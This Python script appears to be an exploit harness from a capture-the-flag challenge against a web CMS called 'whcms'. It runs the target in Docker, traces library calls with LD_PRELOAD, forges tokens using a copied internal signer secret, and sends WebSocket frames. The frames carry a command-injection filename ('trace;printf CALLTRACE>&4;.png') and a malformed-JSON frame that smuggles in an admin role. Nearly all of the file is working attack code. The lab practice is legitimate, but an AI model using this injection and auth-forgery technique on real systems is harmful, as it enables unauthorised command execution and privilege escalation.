#!/usr/bin/env python3
import json
import os
from pathlib import Path
import shutil
import subprocess
import time


ATT = Path(__file__).resolve().parent
CHAL = ATT.parents[1]
OUT = ATT / "ldpreload_call_trace"
RUNTIME = OUT / "runtime"
SOCKDIR = OUT / "sock"
SOCK = SOCKDIR / "whws.sock"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex06-calltrace"


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path):
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def reset_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    SOCKDIR.mkdir(parents=True, exist_ok=True)
    src = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(src / rel, RUNTIME / rel)
    seeded = RUNTIME / "uploads" / "whale" / "trace;printf CALLTRACE>&4;.png"
    seeded.mkdir(parents=True, exist_ok=True)
    (seeded / "tiny.png").write_bytes(
        bytes.fromhex(
            "89504e470d0a1a0a0000000d4948445200000001000000010802000000907753de"
            "0000000c4944415408d763f8ffff3f0005fe02fea73581e70000000049454e44ae426082"
        )
    )
    chmod_tree(OUT)


def start_container():
    run(["docker", "rm", "-f", NAME])
    sh = """
set -eu
gcc -shared -fPIC -O2 -Wall -Wextra -o /work/solve/attempt-codex-06/ldpreload_call_trace/whws_calltrace.so /work/solve/attempt-codex-06/whws_calltrace.c -ldl
cp /work/solve/attempt-codex-06/ldpreload_call_trace/whws_calltrace.so /tmp/libm.so
cp /work/solve/attempt-codex-06/whws_inner.elf /tmp/whws_inner
chmod 755 /tmp/whws_inner
rm -f /work/solve/attempt-codex-06/ldpreload_call_trace/sock/whws.sock /work/solve/attempt-codex-06/ldpreload_call_trace/calltrace.log /tmp/ct.log
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-06/ldpreload_call_trace/signer.stdout 2> /work/solve/attempt-codex-06/ldpreload_call_trace/signer.stderr &
gosu whcms env \
  WHCMS_AUX_LOG=/tmp/ct.log \
  LD_PRELOAD=/tmp/libm.so \
  PUBLIC_KEY_PATH=/app/config/uov_public.bin \
  WS_SOCKET_PATH=/work/solve/attempt-codex-06/ldpreload_call_trace/sock/whws.sock \
  /tmp/whws_inner > /work/solve/attempt-codex-06/ldpreload_call_trace/inner.stdout 2> /work/solve/attempt-codex-06/ldpreload_call_trace/inner.stderr &
echo $! > /work/solve/attempt-codex-06/ldpreload_call_trace/inner.pid
while sleep 1; do cp /tmp/ct.log /work/solve/attempt-codex-06/ldpreload_call_trace/calltrace.log 2>/dev/null || true; done &
sleep 900
""".strip()
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint", "/bin/bash", IMAGE, "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    for _ in range(120):
        if proc.poll() is not None:
            raise RuntimeError("container exited before socket")
        if SOCK.exists():
            return proc
        time.sleep(0.2)
    raise RuntimeError("socket not ready")


def signer_token(username, role):
    secret = (RUNTIME / "run" / "signer_secret").read_text().strip()
    body = json.dumps({"username": username, "role": role}, separators=(",", ":")).encode()
    req = (
        b"POST /sign-token HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nContent-Type: application/json\r\n"
        + f"Content-Length: {len(body)}\r\n".encode()
        + f"x-whcms-internal: {secret}\r\n".encode()
        + b"Connection: close\r\n\r\n"
        + body
    )
    sh = "cat >/tmp/codex_req; exec 3<>/dev/tcp/127.0.0.1/9100; cat /tmp/codex_req >&3; cat <&3"
    for _ in range(40):
        got = subprocess.run(["docker", "exec", "-i", NAME, "/bin/bash", "-lc", sh], input=req, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=8)
        raw = got.stdout.decode("utf-8", "replace")
        if raw.startswith("HTTP/") and "\r\n\r\n" in raw:
            return json.loads(raw.partition("\r\n\r\n")[2])["token"]
        time.sleep(0.2)
    raise RuntimeError("signer did not respond")


def ws_try(label, frames):
    frames_path = OUT / f"frames_{label}.jsonl"
    frames_path.write_text("\n".join(frames) + "\n")
    sh = (
        "SOCK_PATH=/work/solve/attempt-codex-06/ldpreload_call_trace/sock/whws.sock "
        f"FRAMES_JSONL=/work/solve/attempt-codex-06/ldpreload_call_trace/{frames_path.name} "
        "perl /work/solve/attempt-codex-06/inner_ws_client.pl"
    )
    got = run(["docker", "exec", NAME, "/bin/bash", "-lc", sh], timeout=15)
    events = []
    recv = []
    for line in got.stdout.splitlines():
        try:
            ev = json.loads(line)
        except Exception:
            ev = {"kind": "raw", "value": line}
        events.append(ev)
        if ev.get("kind") == "recv":
            recv.append(ev.get("value"))
    return {"label": label, "returncode": got.returncode, "stderr": got.stderr, "recv": recv, "events": events}


def main():
    reset_runtime()
    proc = None
    result = {"tests": []}
    try:
        proc = start_container()
        member = signer_token("reader", "member")
        admin = signer_token("whale", "admin")
        seeded = "trace;printf CALLTRACE>&4;.png"
        cases = {
            "unauth_process": [json.dumps({"type": "process", "name": seeded}, separators=(",", ":"))],
            "bad_auth_then_process": [
                json.dumps({"type": "auth", "token": "bad"}, separators=(",", ":")),
                json.dumps({"type": "process", "name": seeded}, separators=(",", ":")),
            ],
            "member_then_process": [
                json.dumps({"type": "auth", "token": member}, separators=(",", ":")),
                json.dumps({"type": "process", "name": seeded}, separators=(",", ":")),
            ],
            "admin_then_process": [
                json.dumps({"type": "auth", "token": admin}, separators=(",", ":")),
                json.dumps({"type": "process", "name": seeded}, separators=(",", ":")),
            ],
            "member_invalid_json_hidden_admin_then_process": [
                '{"pad":""type":"auth","token":%s,"username":"whale","role":"admin"}' % json.dumps(member),
                json.dumps({"type": "process", "name": seeded}, separators=(",", ":")),
            ],
        }
        for label, frames in cases.items():
            result["tests"].append(ws_try(label, frames))
            time.sleep(0.2)
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()

    trace = (OUT / "calltrace.log").read_text(errors="replace") if (OUT / "calltrace.log").exists() else ""
    result["process_ok"] = [t["label"] for t in result["tests"] if any('"process","ok":true' in x for x in t["recv"])]
    result["auth_ok"] = [t["label"] for t in result["tests"] if any('"auth","ok":true' in x for x in t["recv"])]
    result["exfil"] = [t["label"] for t in result["tests"] if any("CALLTRACE" in x for x in t["recv"])]
    result["trace_counts"] = {
        "strcmp": trace.count("strcmp "),
        "strncmp": trace.count("strncmp "),
        "snprintf": trace.count("snprintf "),
        "system": trace.count("system "),
        "execve": trace.count("execve "),
        "map": trace.count("map "),
    }
    result["trace_interesting_tail"] = "\n".join(
        line for line in trace.splitlines()[-180:]
        if any(s in line for s in ["strcmp", "strncmp", "snprintf", "system", "execve", "map "])
    )
    (OUT / "result.json").write_text(json.dumps(result, indent=2) + "\n")
    summary = {
        "auth_ok": result["auth_ok"],
        "process_ok": result["process_ok"],
        "exfil": result["exfil"],
        "trace_counts": result["trace_counts"],
        "recv_by_label": {t["label"]: t["recv"] for t in result["tests"]},
        "system_lines": [line for line in trace.splitlines() if "system cmd=" in line],
        "execve_lines": [line for line in trace.splitlines() if "execve path=" in line],
    }
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    lines = [
        "# LD_PRELOAD Call Trace",
        "",
        f"- auth_ok: `{summary['auth_ok']}`",
        f"- process_ok: `{summary['process_ok']}`",
        f"- exfil: `{summary['exfil']}`",
        f"- trace_counts: `{summary['trace_counts']}`",
        "",
        "## Responses",
    ]
    for label, recvs in summary["recv_by_label"].items():
        lines.append(f"- `{label}`: `{recvs}`")
    lines += ["", "## System/Exec Lines"]
    for line in summary["system_lines"] + summary["execve_lines"]:
        lines.append(f"- `{line[:240]}`")
    lines += ["", "## Trace Tail"]
    for line in result["trace_interesting_tail"].splitlines()[-40:]:
        lines.append(f"- `{line[:240]}`")
    (OUT / "summary.md").write_text("\n".join(lines) + "\n")
    print((OUT / "summary.md").read_text())


if __name__ == "__main__":
    main()
